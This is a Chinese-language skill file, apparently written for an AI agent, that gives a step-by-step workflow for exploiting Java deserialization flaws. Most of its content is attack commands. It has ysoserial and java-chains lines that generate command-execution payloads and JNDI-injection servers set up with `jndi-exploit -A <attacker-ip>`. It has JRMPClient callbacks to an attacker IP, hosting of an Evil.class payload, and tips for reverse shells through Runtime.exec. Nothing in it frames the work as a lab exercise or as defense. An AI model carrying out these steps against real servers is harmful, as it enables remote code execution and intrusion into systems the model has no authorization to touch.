---
name: java-deserialization
description: Java native-serialization exploit workflow (`ysoserial` gadget generation, `java-chains` chain discovery/preset generation, format/sink identification for HTTP params, cookies, RMI/JRMP/T3/JNDI and base64-blob entry points, plus gadget-class availability checks against the target's library stack).
---

# Java 反序列化利用 Skill (`java-deserialization`)

遇到 Java 序列化入口（`rO0AB...` / `aced0005` 字节流、`JSESSIONID`/`rememberMe`/`viewState` 等 Cookie、RMI/JRMP、T3/IIOP、JNDI、`Content-Type: application/x-java-serialized-object`）时，**严禁只凭一个通用 payload 盲打**。统一按 **「确认格式与落地入口 → 枚举目标依赖栈 → 选 gadget 生成 → 通道投递验证」** 执行。

配套工具与脚本（容器内已安装，`PATH` 中可直接调用）：
- `ysoserial`：frohoff ysoserial `all` 聚合包（`/opt/ysoserial/ysoserial-all.jar`）。已用包装脚本预置 JDK 17+ 必需的 `--add-opens` / `--add-exports`，**直接调 `ysoserial <Payload> '<cmd>' > payload.bin`，严禁手写裸 `java -jar`**（否则 JDK 17 会抛 `IllegalAccessError`）。
- `java-chains`（别名 `chains`、`java-chains-cli`）：离线 gadget/链式预设库，`java-chains ai bootstrap --execution local --json` 列出可用 preset，`java-chains generate preset --execution local --preset-id <id> --payload <p> --input k=v --out ./artifacts/p.bin --json` 直接产出字节流（多数常见链已内置，优先它）。
- `scripts/jndi_ref_probe.py`（位于 `/opt/suisei-skills/java-deserialization/scripts/jndi_ref_probe.py`）：内置独立 LDAP/LDAPS（自动生成自签 TLS）测试应答器，支持 `reference`（`javaFactory` / `javaReferenceAddress`）、`serialized`（`javaSerializedData`）与 `referral` 三种模式，禁止从零手写 ASN.1 BER 字节流。
- `javac` / `jar` / `jmod` / `cfr` / `javaobj-py3`：**镜像已装完整 JDK（openjdk-17-jdk-headless）**，可直接现场编译自定义 ObjectFactory / Reference / 测试类并 `jar cf` 打包 JAR/WAR；`cfr` 反编译目标 JAR（优先输出到共享 `artifacts/`）；`javaobj` 解析 `aced0005` 字节流。若 `javac: command not found` 说明运行在旧镜像上，改用 `java-chains` 现成 payload，不要再遍历 `/usr/lib/jvm` 找 JDK。
- `jndi-exploit`（welk1n JNDI-Injection-Exploit）：一条命令同时起 HTTP(8180)+RMI(1099)+LDAP(1389) 并直接打印全部 JNDI 链接，**最快拿到可投递 link 的方式**：`jndi-exploit -C '<cmd>' -A <attacker-ip>`。
- `rmg`（remote-method-guesser）：`rmg scan <host> <port>` 枚举 RMI 服务、`rmg enum` 列绑定对象、`rmg listen -i <ip>` 起 JRMP 监听、`rmg serial` 打 RMI 默认组件、`rmg roguejmx` 起恶意 JMX。
- `serdump`（SerializationDumper）：解析序列化字节流结构，判定 gadget/格式：`serdump -r p.bin`。
- `ysoserial-net`：.NET 反序列化 gadget 生成（mono 运行）：`ysoserial-net -g TypeConfuseDelegateMono -f BinaryFormatter -c '<cmd>' -o base64`。**仅部分 gadget 在 mono 可用，见 `references/gadget-chains.md` 第 6 节清单**。
- 专项参考：`references/gadget-chains.md`（常见 Gadget 兼容性矩阵）、`references/jmx-mbean-jndi.md`（Spring Boot Actuator / Jolokia / Tomcat MBean / JNDI 隔离原则与排障参考）。

---

## 一、第一步：确认序列化格式与落地入口

1. **识别字节流魔数**：`aced0005`（Java 原生序列化）→ ysoserial/java-chains 直接可用；其它（Hessian/`c1`、JSON `@type`、Protostuff、Kryo）走对应反序列化组件，不属于 ysoserial 主战场。
2. **定位入口**：抓包或 `asset_fingerprint` 得到的 Cookie/参数/请求头/base64 blob；对可疑值 `base64 -d | xxd | head` 确认是否 `aced0005`，或先由 `javaobj.loads()` 解析出类名反推依赖。
3. **JNDI / RMI / JRMP / T3**：注意错误回显是否出现 `javax.naming`、`weblogic.rjvm`、`java.rmi` 等字符，据此切换 `JRMPClient`/`JRMPListener`/`JNDI` 路径。

---

## 二、第二步：枚举目标依赖栈（决定选哪条链）

gadget 链是否成立**完全取决于目标 classpath 里有哪些库**。先用以下方式收集依赖版本，写入 `recon`：

- 版本泄露：`/actuator/env`、`/actuator/beans`、错误堆栈、`Server`/`X-Powered-By`、`spring-boot-starter-*` 依赖；
- 已知产品默认链：按 `references/gadget-chains.md` 对照（CommonsCollections 版本、Spring、Groovy、Hibernate、Shiro、Fastjson/Jackson 等）；
- 命中产品/版本后先查 `vollection` 确认是否存在公开反序列化 CVE（如 Shiro `rememberMe` 硬编码 key、WebLogic T3）。

---

## 三、第三步：生成 payload（优先 java-chains，再 ysoserial）

```bash
# 优先：用 java-chains 生成（更全，自动处理 JDK 模块与多种链）
java-chains ai bootstrap --execution local --json | jq '.presets[] | select(.name|test("CommonsCollections";"i"))'
java-chains generate preset --execution local --preset-id <id> --payload '<cmd>' --out ./artifacts/p.bin --json

# 兜底：ysoserial 指定 gadget
ysoserial CommonsCollections6 'id' > ./artifacts/cc6.bin
ysoserial URLDNS 'http://<your-collab-or-own-ip>/probe' > ./artifacts/dns.bin   # 无回显时的 OOB 验证首选
ysoserial JRMPClient '<attacker_ip>:1099' > ./artifacts/jrmp.bin

# 检查生成结果
xxd ./artifacts/cc6.bin | head -2   # 应以 aced0005 开头
```

**选链与 OOB 优先级**（详见 `references/gadget-chains.md`）：
1. 有回显/命令执行结果 → 直接命中链（CommonsCollections6/7、Spring1/2、Hibernate1 等）。
2. 无回显 → 先 `URLDNS`/`JRMPClient` 打外部 DNS/端口确认“能反序列化”，再换命令链。
3. 写文件/反弹 shell → 用链里 `cmd` 走 `Runtime.exec`，注意受 JDK 限制（无 bash 时用 `sh -c`、`base64` 解码写入）。

---

## 四、第四步：投递与验证

- **HTTP 参数/Cookie**：base64 或 raw 二进制直接塞入，注意 `Content-Type` 与 Shiro 等组件需要 `rememberMe=<base64>` 前缀特征；必要时 URL-encode。
- **RMI/JRMP**：优先 `rmg scan <host> <port>` 摸清服务，`rmg listen -i <own-ip>` 起 JRMP 监听，再用 `ysoserial JRMPClient '<ip>:<port>'` 触发回连；也可 `ysoserial JRMPListener <port> '<cmd>'`。
- **JNDI（最高频，禁止手搓 BER）**：
  1. 最省事：`jndi-exploit -C '<cmd>' -A <own-ip>` → 直接拿到 `rmi://`、`ldap://` 全套链接，逐个投递。
  2. 需定制（TLS、特定 Factory、referral、serialized 数据）：用 `scripts/jndi_ref_probe.py`（`--mode reference|serialized|referral`、`--tls`）。
  3. 自建 `Evil.class` 托管：`javac Evil.java && jar cf evil.jar Evil.class`，`python3 -m http.server 8000` 托管，`--codebase http://<ip>:8000/`。
  4. 判定依据：观察目标端 Bind/Search 到达 `jndi_ref_probe.py` 日志，再根据错误回显（`ClassNotFoundException` / `NamingException` / 工厂异常）迭代 Factory 与 payload。
- 每轮结果用 `record_fact` 记录：`path: "deser/<component>"`，写明链名、目标依赖版本、字节流来源与命中证据；失败记 `negative/deser/<component>` 并说明缺哪个依赖库。

> ysoserial 在现代 JDK 上有已知不兼容项（如 `CommonsCollections5`、`Vaadin1`、`MozillaRhino1` 因 `BadAttributeValueExpException.val` 字段类型变化报错，`Groovy1`/`JSON1` 依赖已移除的内部 API）。生成失败时优先切 java-chains 的同名链或换 `CommonsCollections6/7`、`CommonsBeanutils1` 等兼容性更好的链，而不是死磕单一 payload。
